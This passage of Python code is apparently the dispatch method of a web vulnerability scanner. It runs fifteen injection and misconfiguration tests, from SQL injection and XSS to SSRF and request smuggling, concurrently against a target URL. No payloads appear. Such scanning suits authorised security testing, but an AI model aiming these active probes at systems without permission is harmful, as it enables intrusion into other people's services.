        all_findings = []

        tests = [
            ('SQL Injection', self.test_sql_injection),
            ('XSS', self.test_xss),
            ('Command Injection', self.test_command_injection),
            ('SSTI', self.test_ssti),
            ('LFI', self.test_lfi),
            ('SSRF', self.test_ssrf),
            ('Open Redirect', self.test_open_redirect),
            ('XXE', self.test_xxe),
            ('NoSQL Injection', self.test_nosqli),
            ('LDAP Injection', self.test_ldapi),
            ('XPath Injection', self.test_xpathi),
            ('CRLF Injection', self.test_crlf),
            ('Prototype Pollution', self.test_prototype_pollution),
            ('Race Condition', self.test_race_condition),
            ('Host Header Injection', self.test_host_header_injection),
        ]

        executor = ThreadPoolExecutor(max_workers=6)
        futures = {executor.submit(t, url, params): n for n, t in tests}
        try:
            for future in as_completed(futures, timeout=35):
                try:
                    results = future.result()
                    all_findings.extend(results)
                except:
                    continue
        except TimeoutError:
            for f in futures:
                f.cancel()
        finally:
            executor.shutdown(wait=False)

        try:
            smuggling = self.test_smuggling(url)
            all_findings.extend(smuggling)
        except:
            pass

        return all_findings
